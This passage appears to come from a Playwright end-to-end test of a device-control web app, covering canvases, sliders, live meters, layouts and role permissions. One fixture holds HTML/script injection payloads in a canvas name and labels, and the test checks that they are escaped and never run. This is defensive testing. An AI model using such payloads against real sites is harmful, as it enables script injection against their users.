        if shots: await owner.screenshot(path=f"{shots}/9e-automations-paused.png", full_page=True)
        await owner.click("#autoPause"); await owner.locator("#autoStatus", has_text="1 enabled").wait_for(timeout=8000)
        await owner.locator("#autoRules button", has_text="Disable").click()
        await owner.locator("#autoRules .chip", has_text="Disabled").wait_for(timeout=8000)
        # What a Save step stored is listed, with the rule that stored it, and can be removed once no rule uses it.
        check("with nothing saved there is no Saved values card", await owner.locator("#secSaved").is_hidden())
        keep = {"kind": "automation", "name": "Keep level", "do": [{"save": [{"device": "sim-console", "key": LEVEL}], "as": "before-talk"}]}
        await owner.evaluate("(rule) => fetch('/admin/api/automation/save', {method:'POST', headers:{'content-type':'application/json'}, body: JSON.stringify({id:'keep-level', rule})}).then(r => r.json())", keep)
        await owner.goto(base + "/admin/automations"); await owner.wait_for_selector("#autoProposed .item")
        await owner.locator("#autoProposed button", has_text="Approve").click(); await confirm()
        await owner.click("#dlgOk"); await owner.wait_for_selector("#dlg:not([open])", state="attached")
        kept = owner.locator("#autoRules .item", has_text="Keep level")
        await kept.wait_for(timeout=8000)
        await kept.locator("button", has_text="Enable").click(); await act()
        await kept.locator(".chip", has_text="Enabled").wait_for(timeout=8000)
        await kept.locator("button", has_text="Run now").click()
        await owner.locator("#secSaved:not([hidden]) .item").wait_for(timeout=8000)
        told = await owner.locator("#autoSaved").inner_text()
        check("saved values are listed by name, with how many, by which rule, and what uses them", all(w in told for w in ["before-talk", "1 value", "By Keep level", "Used by: Keep level"]) and "Saved " in told, told)
        check("saved values a rule still uses cannot be removed", await owner.locator("#autoSaved button").count() == 0)
        if shots: await owner.screenshot(path=f"{shots}/9f-saved-values.png", full_page=True)
        await kept.locator("button", has_text="Remove").click()
        await owner.locator("#autoSaved button", has_text="Remove").wait_for(timeout=8000)
        check("with the rule gone they are still listed, by the rule's id", "By keep-level" in await owner.locator("#autoSaved").inner_text())
        await owner.locator("#autoSaved button", has_text="Remove").click()
        await owner.locator("#secSaved").wait_for(state="hidden", timeout=8000)
        check("removed, the card is gone", await owner.locator("#autoSaved .item").count() == 0)
        await place("Settings"); await owner.wait_for_selector("#secConfig:not([hidden]) #configTrust")
        canvas_dir = os.path.join(re.search(r"in (.+)/devices\.", await owner.locator("#configWhere").inner_text()).group(1), "screens", "canvas")
        fixtures = os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "fixtures", "canvas")
        for name in ["switcher", "run-sheet"]:
            with open(os.path.join(fixtures, name + ".json")) as src, open(os.path.join(canvas_dir, name + ".json"), "w") as dst: dst.write(src.read())
        with open(os.path.join(canvas_dir, "broken.json"), "w") as f:
            json.dump({"kind": "canvas", "name": "Half written", "pages": [{"name": "One", "pieces": [{"type": "slider", "at": [1, 1], "key": "level"}]}]}, f)
        with open(os.path.join(canvas_dir, "words.json"), "w") as f:
            json.dump({"kind": "canvas", "name": "<img src=x onerror=parent.postMessage({type:'set'},'*')>", "pages": [{"name": "<b>One</b>", "pieces": [{"type": "label", "at": [1, 1, 4, 1], "text": "<script>document.title='run'</script><img src=x>"}, {"type": "label", "at": [1, 2, 4, 1], "text": "second"}]}]}, f)
        await owner.goto(base + "/s/canvas")
        cv = owner.frame_locator("#screen")
        await cv.locator("#switchList [data-id]").nth(4).wait_for(state="attached", timeout=8000)
        names = await cv.locator("#switchList [data-id]").all_text_contents()
        check("canvases written as files are there beside the one made on the page", names == ["<img src=x onerror=parent.postMessage({type:'set'},'*')>", "Half written", "Run sheet", "Stage lamp", "Switcher"], str(names))
        await choose(cv, "words"); await cv.locator("#board .label").first.wait_for()
        check("every word of a canvas is shown as words and never run", await cv.locator("#board img, #board script, #switchList img").count() == 0 and "<script>" in await cv.locator("#board .label").first.inner_text() and await next(f for f in owner.frames if "/screens/canvas/" in f.url).title() == "Skillfully: canvas")
        await choose(cv, "broken"); await cv.locator("#blank li").first.wait_for()
        told = await cv.locator("#blank").inner_text()
        check("a canvas that cannot be drawn says which file and what is wrong with it", "Canvas has errors" in told and "broken.json" in told and "Page 1, piece 1 (slider)" in told and "needs a key such as" in told, told)
        # From here, note every value the hub sends this screen.
        canvas_frame = next(f for f in owner.frames if "/screens/canvas/" in f.url)
        await canvas_frame.evaluate("() => { window.heard = []; addEventListener('message', (e) => { if (e.data && e.data.type === 'state') window.heard.push(...Object.keys(e.data.values)); }); }")
        await choose(cv, "switcher"); await cv.locator("#board button.piece", has_text="Outlet 3").wait_for(timeout=8000)
        await owner.wait_for_timeout(300)
        heard = await canvas_frame.evaluate("() => window.heard")
        check("a canvas tells the hub which values it is showing, and is sent those and no others", 8 <= len(set(heard)) <= 16 and all(k.startswith(("switch/outlet/", "generic/")) for k in heard), f"{len(set(heard))} values: {sorted(set(heard))[:6]}")

        # --- A slider tied to an action that takes a number: done once, when it is let go ---
        with open(os.path.join(canvas_dir, "lamp-level.json"), "w") as f:
            json.dump({"kind": "canvas", "name": "Lamp level", "pages": [{"name": "One", "pieces": [
                {"type": "readout", "at": [1, 1, 4, 1], "key": "generic/reading/level", "device": lamp_id, "title": "Level now"},
                {"type": "slider", "at": [1, 2, 4, 1], "key": "generic/action/level", "device": lamp_id, "sends": "level", "min": 0, "max": 100, "shows": {"key": "generic/reading/level"}, "title": "Level"}]}]}, f)
        await owner.goto(base + "/s/canvas")
        cv = owner.frame_locator("#screen")
        await cv.locator("#switchList [data-id]", has_text="Lamp level").wait_for(state="attached", timeout=8000)
        await choose(cv, "lamp-level")
        knob = cv.locator("#board .slider")
        await knob.wait_for()
        now = cv.locator("#board .readout .num")
        await owner.wait_for_timeout(800)
        was = (await now.inner_text()).strip()
        check("a slider tied to an action rests where the device says the thing is", was not in ("", "—") and await knob.get_attribute("aria-valuenow") == was, f"{await knob.get_attribute('aria-valuenow')} {await now.inner_text()}")
        box = await knob.locator(".track").bounding_box()
        await owner.mouse.move(box["x"] + box["width"] * 0.1, box["y"] + box["height"] / 2)
        await owner.mouse.down()
        for part in (0.25, 0.5, 0.7, 0.8):
            await owner.mouse.move(box["x"] + box["width"] * part, box["y"] + box["height"] / 2)
            await owner.wait_for_timeout(120)
        await owner.wait_for_timeout(500)
        check("while it is being moved, nothing is sent: the device is where it was", (await now.inner_text()).strip() == was and (await knob.get_attribute("aria-valuenow")) not in ("30", None), f"{await now.inner_text()} {await knob.get_attribute('aria-valuenow')}")
        await owner.mouse.up()
        for _ in range(60):
            if (await now.inner_text()).strip() == "80": break
            await owner.wait_for_timeout(100)
        check("let go, the action is done once with the number it was let go at", (await now.inner_text()).strip() == "80" and await knob.get_attribute("aria-valuenow") == "80", f"{await now.inner_text()} {await knob.get_attribute('aria-valuenow')}")
        if shots: await owner.screenshot(path=f"{shots}/12-canvas-action-slider.png")

        # --- Every other kind of piece, on a canvas of two pages ---
        import datetime
        # Four minutes on, to the minute: between three and four are left now, and still over one when it is read.
        soon = (datetime.datetime.now() + datetime.timedelta(minutes=4)).strftime("%H:%M")
        with open(os.path.join(canvas_dir, "every-piece.json"), "w") as f:
            json.dump({"kind": "canvas", "name": "Every piece", "pages": [
                {"name": "Main", "pieces": [
                    {"type": "light", "at": [1, 1, 2, 1], "key": "generic/reading/power", "device": lamp_id, "is": "on", "color": "red", "title": "Lamp is on"},
                    {"type": "meter", "at": [3, 1, 2, 1], "key": "generic/reading/level", "device": lamp_id, "min": 0, "max": 100, "title": "Level"},
                    {"type": "choice", "at": [1, 2, 4, 1], "key": "generic/action/level", "device": lamp_id, "sends": "level", "shows": {"key": "generic/reading/level"}, "title": "Preset",
                     "options": [{"value": 10, "title": "Low"}, {"value": 50, "title": "Half"}, {"value": 90, "title": "High"}]},
                    {"type": "stepper", "at": [1, 3, 2, 1], "key": "generic/action/level", "device": lamp_id, "sends": "level", "shows": {"key": "generic/reading/level"}, "min": 0, "max": 100, "step": 10, "title": "Level"},
                    {"type": "choice", "at": [3, 3, 2, 1], "key": "switch/outlet/4/on", "options": [{"value": True, "title": "On"}, {"value": False, "title": "Off"}], "title": "Outlet 4"},
                    {"type": "countdown", "at": [1, 4, 4, 2], "until": soon, "title": "Starts"},
                    {"type": "goto", "at": [1, 6, 2, 1], "page": "Lights", "color": "blue"},
                    {"type": "meter", "at": [3, 6, 2, 1], "key": "console/input/2/meter", "title": "In 2"},
                    {"type": "meter", "at": [1, 7, 1, 4], "key": "console/input/2/meter", "title": "Up"}]},
                {"name": "Lights", "pieces": [{"type": "goto", "at": [1, 1, 2, 1], "page": "Main", "title": "Back"}]}]}, f)
        await owner.goto(base + "/s/canvas")
        cv = owner.frame_locator("#screen")
        await cv.locator("#switchList [data-id]", has_text="Every piece").wait_for(state="attached", timeout=8000)
        await choose(cv, "every-piece")
        await cv.locator("#board .updown").wait_for()
        await owner.wait_for_timeout(600)
        check("every new kind of piece is drawn, and none says it cannot be used", await cv.locator("#board .piece").count() == 9 and await cv.locator("#board .piece.off").count() == 0, f"{await cv.locator('#board .piece').count()} drawn, {await cv.locator('#board .piece.off').count()} off")
        lamp_power = (await state(lamp_id)).get("generic/reading/power")
        check("a light is lit while its value is what lights it", ("lit" in (await cv.locator("#board .light").get_attribute("class"))) == (lamp_power == "on"), f"{lamp_power} {await cv.locator('#board .light').get_attribute('class')}")
        preset = cv.locator("#board .choice", has_text="Preset")
        await preset.get_by_role("radio", name="High").click()
        meter_num = cv.locator("#board .meter:not(.live) .num")
        for _ in range(50):
            if (await meter_num.inner_text()).strip() == "90": break
            await owner.wait_for_timeout(100)
        check("a choice tied to an action does it with the option pressed, and a meter shows what the device then reports", (await meter_num.inner_text()).strip() == "90" and await preset.get_by_role("radio", name="High").get_attribute("aria-checked") == "true" and await preset.get_by_role("radio", name="Half").get_attribute("aria-checked") == "false", f"{await meter_num.inner_text()}")
        await cv.locator("#board .updown").get_by_role("button", name="Less Level").click()
        for _ in range(50):
            if (await meter_num.inner_text()).strip() == "80": break
            await owner.wait_for_timeout(100)
        check("a stepper takes it down by a step, from what the device holds", (await meter_num.inner_text()).strip() == "80" and (await cv.locator("#board .updown .num").inner_text()).strip() == "80", await meter_num.inner_text())
        # One of the device's own meters. Its readings are not values: they come several times a second, and
        # the hub passes them on only because this canvas is showing one.
        live = cv.locator("#board .meter.live.across")
        cf = next(f for f in owner.frames if "/screens/canvas/" in f.url)
        # The bar is what its cover leaves showing: the cover is the part of the meter above the level.
        READ = """() => { const m = document.querySelector('#board .meter.live'); const t = getComputedStyle(m.querySelector('.cover')).transform;
          return { num: m.querySelector('.num').textContent, scale: t === 'none' ? null : Math.round((1 - Number(t.slice(7, -1).split(',')[0])) * 1e4) / 1e4, peak: !m.querySelector('.peak').hidden, now: m.getAttribute('aria-valuenow'),
            level: m.dataset.level || '', said: m.getAttribute('aria-valuetext'), high: m.querySelector('.fill').style.getPropertyValue('--high-at'), over: m.querySelector('.fill').style.getPropertyValue('--over-at'),
            ink: getComputedStyle(m.querySelector('.peak')).backgroundColor }; }"""
        # A page that is not the one in front is drawn seldom, and a meter is drawn, not stored.
        await owner.bring_to_front()
        await cf.evaluate(ASK, ["sim-console", "console/input/2/mute", False])
        await cf.evaluate(ASK, ["sim-console", "console/input/2/fader", 0])
        # Long enough for anything louder from before the fader moved to have been let go of.
        await owner.wait_for_timeout(2000)
        seen = []
        for _ in range(40):
            got = await cf.evaluate(READ)
            if got["num"].endswith(" dB") and float(got["num"][:-3]) > -30: seen.append(got)
            if len(seen) >= 6: break
            await owner.wait_for_timeout(150)
        loud = seen[-1] if seen else await cf.evaluate(READ)
        check("a meter tied to one of the device's own meters moves with it: a bar, a mark at the highest, and that highest as the number",
              await live.count() == 1 and len(seen) >= 6 and all(-23 <= float(g["num"][:-3]) <= -13 and 0.3 < g["scale"] < 0.99 and g["peak"] and g["now"] == g["num"][:-3] for g in seen)
              and len({g["scale"] for g in seen}) > 1 and await live.get_attribute("role") == "meter", str(seen[-3:] or loud))
        check("what a meter reads is never among the values the hub holds", "console/input/2/meter" not in await state("sim-console"))
        # Its length is painted in the colors of its range: where its kind says a reading is high, and too much.
        check("a meter is marked where its kind of device says a reading is high and where it is too much",
              60 < float(loud["high"][:-1]) < float(loud["over"][:-1]) < 100 and all(g["level"] == "" and g["said"] == g["num"] for g in seen), str(loud))
        plain = loud["ink"]
        await cf.evaluate(ASK, ["sim-console", "console/input/2/fader", 10])
        for _ in range(40):
            got = await cf.evaluate(READ)
            if got["level"] == "high": break
            await owner.wait_for_timeout(150)
        check("past that mark, the highest of the last moment says so: in its color, and in words for whoever cannot see color",
              got["level"] == "high" and got["said"] == got["num"] + ", high" and got["ink"] != plain, str(got))
        await cf.evaluate(ASK, ["sim-console", "console/input/2/fader", 0])
        for _ in range(40):
            got = await cf.evaluate(READ)
            if got["level"] == "" and got["num"].endswith(" dB") and float(got["num"][:-3]) < -13: break
            await owner.wait_for_timeout(150)
        check("and back under it, it no longer does", got["level"] == "" and got["ink"] == plain, str(got))
        # The same meter standing up. However narrow it is, its number is whole in it and its bar stays in the middle.
        STANDING = """() => { const m = document.querySelector('#board .meter.live.up'), n = m.querySelector('.num'), a = m.getBoundingClientRect(), t = m.querySelector('.track').getBoundingClientRect();
          return { num: n.textContent, cut: n.scrollWidth > n.clientWidth, off: Math.abs((t.left + t.width / 2) - (a.left + a.width / 2)), wide: a.width }; }"""
        async def standing():
            got = []
            for _ in range(12):
                got.append(await cf.evaluate(STANDING)); await owner.wait_for_timeout(150)
            return got
        roomy = await standing()
        check("a standing meter with room gives its number to a tenth, with no unit, and never cut short",
              all(re.fullmatch(r"-\d+\.\d", g["num"]) and not g["cut"] and g["off"] < 0.6 for g in roomy), str(roomy[-2:]))
        await cf.evaluate("() => { document.querySelector('#board .meter.live.up').style.width = '32px'; }")
        await owner.wait_for_timeout(400)
        narrow = await standing()
        check("one too narrow for that gives whole numbers instead: nothing is cut off, and the bar stays in the middle of it",
              all(re.fullmatch(r"-\d+", g["num"]) and not g["cut"] and g["off"] < 0.6 and g["wide"] < 33 for g in narrow), str(narrow[-2:]))
        await cf.evaluate("() => { document.querySelector('#board .meter.live.up').style.width = ''; }")
        await cf.evaluate(ASK, ["sim-console", "console/input/2/mute", True])
        for _ in range(50):
            got = await cf.evaluate(READ)
            if got["num"] == "-90 dB" and got["scale"] == 0: break
            await owner.wait_for_timeout(100)
        check("when the sound stops the bar falls away and the number follows it down", got["num"] == "-90 dB" and got["scale"] == 0, str(got))
        await cf.evaluate(ASK, ["sim-console", "console/input/2/mute", False])
        outlet = cv.locator("#board .choice", has_text="Outlet 4")
        was_on = (await state("sim-switch"))["switch/outlet/4/on"]
        await outlet.get_by_role("radio", name="Off" if was_on else "On").click()
        for _ in range(50):
            if (await state("sim-switch"))["switch/outlet/4/on"] != was_on: break
            await owner.wait_for_timeout(100)
        check("a choice tied to a value sets it, and the one the device now holds is lit", (await state("sim-switch"))["switch/outlet/4/on"] == (not was_on) and await outlet.get_by_role("radio", name="Off" if was_on else "On").get_attribute("aria-checked") == "true")
        left = (await cv.locator("#board .countdown .num").inner_text()).strip()
        check("a countdown counts down to its time, marked as close in the last five minutes", left[0] in "1234" and ":" in left and "soon" in await cv.locator("#board .countdown").get_attribute("class"), left)
        if shots: await owner.screenshot(path=f"{shots}/14-canvas-every-piece.png")
        await cv.locator("#board button.goto", has_text="Lights").click()
        await cv.locator("#board button.goto", has_text="Back").wait_for(timeout=5000)
        await cv.locator("#board button.goto", has_text="Back").click()
        await cv.locator("#board .updown").wait_for(timeout=5000)
        check("a page button goes to its page, and one there comes back", True)
        await choose(cv, "lamp-level")
        knob = cv.locator("#board .slider"); now = cv.locator("#board .readout .num")
        await knob.wait_for()

        # --- On a wide screen a canvas uses the room there is ---
        narrow = (await cv.locator("#board").bounding_box())["width"]
        await owner.set_viewport_size({"width": 1440, "height": 900})
        await owner.wait_for_timeout(400)
        wide = (await cv.locator("#board").bounding_box())["width"]
        check("on a computer's screen a canvas fills the width, not a strip down the middle", wide > 1380 and narrow < 420, f"{narrow} then {wide}")
        if shots: await owner.screenshot(path=f"{shots}/13-canvas-wide.png")
        box = await knob.locator(".track").bounding_box()
        await owner.mouse.move(box["x"] + box["width"] * 0.8, box["y"] + box["height"] / 2)
        await owner.mouse.down()
        await owner.mouse.move(box["x"] + box["width"] * 0.5, box["y"] + box["height"] / 2)
        await owner.wait_for_timeout(150)
        await owner.mouse.up()
        for _ in range(60):
            if (await now.inner_text()).strip() == "50": break
            await owner.wait_for_timeout(100)
        check("and drawn larger, a slider still lands where the pointer let it go", (await now.inner_text()).strip() == "50", await now.inner_text())
        # Let go of, a slider does not keep the keyboard: a key pressed afterward for something else moves nothing.
        held = await knob.evaluate("(e) => document.activeElement === e")
        await owner.keyboard.press("End"); await owner.keyboard.press("ArrowUp"); await owner.wait_for_timeout(400)
        check("a slider moved by hand lets go of the keyboard when the hand lets go", not held and (await now.inner_text()).strip() == "50", f"{held} {await now.inner_text()}")
        await knob.focus(); await owner.keyboard.press("ArrowUp")
        for _ in range(40):
            if (await now.inner_text()).strip() != "50": break
            await owner.wait_for_timeout(100)
        check("someone who goes to a slider with the keyboard still moves it with the keys", (await now.inner_text()).strip() != "50" and await knob.evaluate("(e) => document.activeElement === e"), await now.inner_text())
        await owner.keyboard.press("ArrowDown")
        for _ in range(40):
            if (await now.inner_text()).strip() == "50": break
            await owner.wait_for_timeout(100)
        await knob.evaluate("(e) => e.blur()")
        await choose(cv, "every-piece"); await cv.locator("#board .updown").wait_for()
        await owner.wait_for_timeout(300)
        fits = await next(f for f in owner.frames if "/screens/canvas/" in f.url).evaluate("() => { const b = document.querySelector('#board').getBoundingClientRect(); return [Math.round(b.width), Math.round(b.bottom), innerHeight]; }")
        check("a taller canvas is drawn as large as fits on the screen, with nothing to scroll", fits[0] > 700 and fits[1] <= fits[2], str(fits))
        if shots: await owner.screenshot(path=f"{shots}/13b-canvas-wide-every-piece.png")

        # --- Full screen, for any screen, from the bar ---
        if await owner.evaluate("document.fullscreenEnabled || !!document.webkitFullscreenEnabled"):
            await owner.locator("#full").click()
            await owner.locator("#bar").wait_for(state="hidden", timeout=5000)
            await owner.wait_for_timeout(400)
            canvas_frame = next(f for f in owner.frames if "/screens/canvas/" in f.url)
            filled = await canvas_frame.evaluate("() => { const b = document.querySelector('#board').getBoundingClientRect(); return [Math.round(b.width), Math.round(b.bottom), innerWidth, innerHeight]; }")
            check("full screen hides the bar, offers the way out, and the canvas still fills the screen", await owner.locator("#bar").is_hidden() and await owner.locator("#unfull").is_visible() and filled[0] > filled[2] - 60 and filled[1] <= filled[3], str(filled))
            if shots: await owner.screenshot(path=f"{shots}/13c-canvas-full-screen.png")
            check("in full screen a canvas is controls only: no name, no Edit, no list of canvases", await cv.locator("#arrange").is_hidden() and await cv.locator("h1").is_hidden() and await cv.locator("#switcher").is_hidden())
            await owner.mouse.move(700, 4)
            await owner.locator("#unfull").click()
            await owner.locator("#bar").wait_for(timeout=5000)
            await cv.locator("#arrange").wait_for()
            check("Exit full screen brings the bar back, and the canvas's own buttons", await owner.locator("#bar").is_visible() and await owner.locator("#unfull").is_hidden())

        # --- A desktop layout of its own: a fine grid that is the whole screen ---
        await cv.locator("#layouts button", has_text="Desktop").click()
        await cv.locator("#blank", has_text="No desktop layout").wait_for()
        check("a canvas drawn only for a phone offers, on Desktop, to create a desktop layout", await cv.get_by_role("button", name="Create desktop layout").is_visible())
        await cv.get_by_role("button", name="Create desktop layout").click(); await cv.locator("#done").wait_for()
        cells = await cv.locator("#board .cell").count()
        check("arranging the new desktop layout shows the whole fine grid, 48 by 27", cells == 48 * 27, str(cells))
        await cv.locator("#addPiece").select_option("button"); await cv.locator("#pickFind").fill("outlet 1 on")
        await cv.locator("#pickList .pick").first.click(); await owner.wait_for_timeout(300)
        spans = await next(f for f in owner.frames if "/screens/canvas/" in f.url).evaluate("() => { const s = document.querySelector('#board .slot'); return [s.style.gridColumn, s.style.gridRow]; }")
        check("a button added to a desktop layout takes about a phone button's room: 4 by 2 fine cells", spans == ["1 / span 4", "1 / span 2"], str(spans))
        await cv.locator("#layouts button", has_text="Mobile").click(); await owner.wait_for_timeout(300)
        check("while arranging, Mobile switches to the canvas as drawn for a phone, untouched", await cv.locator("#board .cell").count() < 48 * 27 and await cv.locator("#board.fixed").count() == 0)
        await cv.locator("#layouts button", has_text="Desktop").click(); await owner.wait_for_timeout(300)
        await cv.locator("#done").click(); await cv.locator("#arrange").wait_for()
        await cv.locator("#board.fixed .piece").first.wait_for()
        drawn = await next(f for f in owner.frames if "/screens/canvas/" in f.url).evaluate("() => { const b = document.querySelector('#board').getBoundingClientRect(); return [Math.round(b.right), Math.round(b.bottom), innerWidth, innerHeight]; }")
        check("kept, the desktop layout is what a wide screen shows, drawn whole within the screen", await cv.locator("#layouts button[aria-pressed=true]").inner_text() == "Desktop" and drawn[0] <= drawn[2] and drawn[1] <= drawn[3], str(drawn))
        await cv.locator("#layouts button", has_text="Mobile").click()
        await cv.locator("#board .updown").first.wait_for()
        check("Mobile shows the phone layout on the same screen", await cv.locator("#board.fixed").count() == 0)
        await cv.locator("#layouts button", has_text="Desktop").click(); await cv.locator("#board.fixed").wait_for()
        await owner.set_viewport_size({"width": 390, "height": 844})
        await owner.goto(base + "/s/canvas")
        cv = owner.frame_locator("#screen")
        await cv.locator("#switchList [data-id]").nth(4).wait_for(state="attached", timeout=8000)
        await choose(cv, "switcher"); await cv.locator("#board button.piece", has_text="Outlet 3").wait_for(timeout=8000)
        canvas_frame = next(f for f in owner.frames if "/screens/canvas/" in f.url)
        lamp_on = cv.locator("#board button.piece", has_text="Lamp on")
        check("a button is lit by a reading of its device", "lit" in await lamp_on.get_attribute("class") and "lit" not in await cv.locator("#board button.piece", has_text="Lamp off").get_attribute("class"), await lamp_on.get_attribute("class"))
        three = cv.locator("#board button.piece", has_text="Outlet 3")
        was = "lit" in await three.get_attribute("class")
        await three.click()
        await cv.locator("#board button.piece.lit", has_text="Outlet 3").wait_for(timeout=5000)
        check("a repeated row of buttons: the one pressed turns the outlet on and lights up", not was and (await state("sim-switch"))["switch/outlet/3/on"] is True)
        if shots: await owner.screenshot(path=f"{shots}/10b-canvas-switcher.png")

        # --- One button, several steps in turn ---
        with open(os.path.join(canvas_dir, "scene.json"), "w") as f:
            json.dump({"kind": "canvas", "name": "Scene", "pages": [{"name": "One", "pieces": [
                {"type": "button", "at": [1, 1, 4, 1], "title": "Walk-in", "steps": [
                    {"key": "switch/outlet/1/on", "value": True},
                    {"key": "switch/outlet/2/brightness", "value": 42},
                    {"wait": 1.5},
                    {"key": "switch/outlet/1/on", "value": False}]},
                {"type": "button", "at": [1, 2, 4, 1], "title": "Broken scene", "steps": [
                    {"key": "switch/outlet/4/on", "value": True},
                    {"key": "switch/outlet/9/on", "value": True}]}]}]}, f)
        await owner.goto(base + "/s/canvas"); cv = owner.frame_locator("#screen")
        await cv.locator("#switchList [data-id]", has_text="Scene").wait_for(state="attached", timeout=8000)
        await choose(cv, "scene")
        walk = cv.locator("#board button.piece", has_text="Walk-in")
        await walk.click()
        await cv.locator("#board button.piece.busy", has_text="Walk-in").wait_for(timeout=3000)
        # The first steps are done while it waits, before the last one.
        midway = {}
        for _ in range(30):
            midway = await state("sim-switch")
            if midway["switch/outlet/1/on"] is True or not await cv.locator("#board button.piece.busy").count(): break
            await owner.wait_for_timeout(50)
        await cv.locator("#board button.piece.busy").wait_for(state="detached", timeout=8000)
        after = await state("sim-switch")
        check("a button with steps does them in turn, waiting where it says, and shows it is busy meanwhile", midway["switch/outlet/1/on"] is True and round(after["switch/outlet/2/brightness"]) == 42 and after["switch/outlet/1/on"] is False, f"{midway.get('switch/outlet/1/on')} {after.get('switch/outlet/2/brightness')} {after.get('switch/outlet/1/on')}")
        await cv.locator("#board button.piece", has_text="Broken scene").click()
        await cv.locator("#said", has_text="Stopped at step 2 of 2").wait_for(timeout=8000)
        check("it stops at the first step that fails and says which", (await state("sim-switch"))["switch/outlet/4/on"] is True)
        await choose(cv, "switcher"); await cv.locator("#board button.piece", has_text="Outlet 3").wait_for(timeout=8000)
        await choose(cv, "run-sheet"); await cv.locator("#board .clock .num").wait_for()
        check("one canvas holds pieces of several devices, and a clock", re.match(r"^\d{1,2}:\d\d:\d\d", await cv.locator("#board .clock .num").inner_text()) is not None and await cv.locator("#board .readout .num").inner_text() == "on" and await cv.locator("#board button.piece[aria-pressed]").count() == 2, await cv.locator("#board").inner_text())
        house = cv.locator("#board .slider", has_text="House lights")
        box = await house.locator(".track").bounding_box()
        await owner.mouse.move(box["x"] + box["width"] * .9, box["y"] + 4); await owner.mouse.down()
        await owner.mouse.move(box["x"] + box["width"] * .3, box["y"] + 4, steps=6); await owner.mouse.up()
        for _ in range(40):
            if abs((await state("sim-switch"))["switch/outlet/2/brightness"] - 30) <= 3: break
            await owner.wait_for_timeout(100)
        dim = (await state("sim-switch"))["switch/outlet/2/brightness"]
        check("a slider lying down sets the brightness it is dragged to", abs(dim - 30) <= 3 and await house.locator(".num").inner_text() == f"{round(dim)}%", f"{dim} {await house.locator('.num').inner_text()}")
        if shots: await owner.screenshot(path=f"{shots}/10c-canvas-run-sheet.png")
        # The owner adds the ear-mix canvas. Nobody has set the owner's own ears, and it says so.
        await cv.locator("#switchName").click(); await cv.locator("#newCanvas").click()
        await cv.locator("#shelf .item", has_text="My monitor mix").get_by_role("button", name="Add").click()
        await cv.locator("#board .slider").first.wait_for(timeout=8000)
        check("a piece that needs something nobody has set for you says so, and sends nothing", await cv.locator("#board .slider.off").count() == 8 and "Not assigned" in await cv.locator("#board .slider").first.inner_text(), await cv.locator("#board .slider").first.inner_text())

        # A canvas of nothing but words is for everyone, so the test's one is taken away again before Sam looks.
        os.remove(os.path.join(canvas_dir, "words.json"))
        # Sam is given the two abilities about Sam's own ears, on Canvas. The same canvas is now Sam's own mix.
        musician = next(r for r in everything["roles"] if r["name"] == "Musician")
        saved = await admin("/admin/api/role", {"role": {**musician, "grants": {**musician["grants"], "canvas": ["see-my-ears", "adjust-my-ears"]}}})
        check("a role can be given part of Canvas", saved.get("ok") is True, json.dumps(saved)[:200])
        # Sam was turned off earlier. The owner turns Sam back on, and Sam signs in again.
        await admin("/admin/api/person/disabled", {"id": sam_id, "disabled": False})
        await pg.goto(base + "/signin"); await pg.fill("#name", "Sam"); await pg.fill("#secret", SAM_PIN); await pg.click("#go")
        await pg.wait_for_url("**/s/one-fader")
        await pg.goto(base + "/s/canvas")
        sv = pg.frame_locator("#screen")
        await sv.locator("#board .slider").first.wait_for(timeout=10000)
        check("Sam is shown the one canvas with anything of Sam's on it, and no way to add, arrange or remove one", await sv.locator("#name").inner_text() == "My monitor mix" and not await sv.locator("#switcher").is_visible() and not await sv.locator("#arrange").is_visible(), await sv.locator("header").inner_text())
        strips = await sv.locator("#board .slider .name").all_inner_texts()
        check("each strip takes its name from the board", len(strips) == 8 and strips[1] == (await state("sim-console"))["console/input/2/name"], str(strips))
        two = sv.locator("#board .slider").nth(1)
        box = await two.locator(".track").bounding_box()
        await pg.mouse.move(box["x"] + 4, box["y"] + box["height"] * .5); await pg.mouse.down()
        await pg.mouse.move(box["x"] + 4, box["y"] + box["height"] * .2, steps=8); await pg.mouse.up()
        # The board ends up where the thumb was let go, and the strip shows what the board holds.
        words = lambda v: ("+" if v > 0 else "") + f"{v:.1f}"
        # Waited for as an outcome: the board and the strip agree, and still agree a moment later. Agreeing once
        # is not enough, since the last step of a drag can still be on its way when the one before it lands.
        level, told, settled = None, "", 0
        for _ in range(80):
            now, said = (await state("sim-console"))["console/input/2/bus/1/level"], await two.locator(".num").inner_text()
            settled = settled + 1 if (now, said) == (level, told) and now > -90 and said == words(now) else 0
            level, told = now, said
            if settled >= 3: break
            await pg.wait_for_timeout(100)
        check("dragging a strip moves that input in Sam's own bus on the board", settled >= 3 and -20 < level < 5, f"{level} {told}")
        if shots: await pg.screenshot(path=f"{shots}/10d-canvas-sam.png")
        sf = next(f for f in pg.frames if "/screens/canvas/" in f.url)
        ack = await sf.evaluate(ASK, ["sim-console", "console/input/2/bus/5/level", 0])
        check("whatever a canvas has on it, Sam's reach stops at Sam's own bus", ack.get("ok") is False and ack.get("error", {}).get("code") == "not_allowed", json.dumps(ack))
        ack = await sf.evaluate(ASK, ["sim-switch", "switch/outlet/1/on", True])
        check("and Sam cannot flip a switch through Canvas", ack.get("ok") is False and (await state("sim-switch"))["switch/outlet/1/on"] is False, json.dumps(ack))
        kept = await sf.evaluate("""() => new Promise((res) => {
          addEventListener("message", (e) => { if (e.data.type === "doc-ack" && e.data.ref === "probe-doc") res(e.data); });
          parent.postMessage({ type: "doc-put", id: "my-ears", doc: { kind: "canvas", name: "Sam's", pages: [] }, ref: "probe-doc" }, "*");
          setTimeout(() => res({ timeout: true }), 1500);
        })""")
        check("or change a canvas", kept.get("ok") is False, json.dumps(kept))
        probes = await sf.evaluate(PROBES)
        check("Canvas is held to the same sandbox as every screen", all(v == "blocked" for k, v in probes.items() if k != "origin") and probes["origin"] == "null", json.dumps(probes))
        await pg.goto(base + "/s/one-fader")

        # --- Arranging a canvas on the screen: choose, drag, size, add, and nothing is kept until Done ---
        def on_disk(name):
            with open(os.path.join(canvas_dir, name + ".json")) as f: return json.load(f)
        async def cells(locator):
            return await locator.evaluate("(e) => [e.style.gridColumn, e.style.gridRow].join(' | ')")
        await choose(cv, "run-sheet"); await cv.locator("#board .clock .num").wait_for()
        before = on_disk("run-sheet")
        await cv.locator("#arrange").click(); await cv.locator("#board .cell").first.wait_for()
        check("arranging shows the grid, and a bar with what can be done", await cv.locator("#bar #done").is_visible() and await cv.locator("#bar #undo").is_disabled() and not await cv.locator("#pick").is_visible())
        outlet = (await state("sim-switch"))["switch/outlet/1/on"]
        one = cv.locator("#board .slot", has=cv.locator("button[aria-pressed]")).first
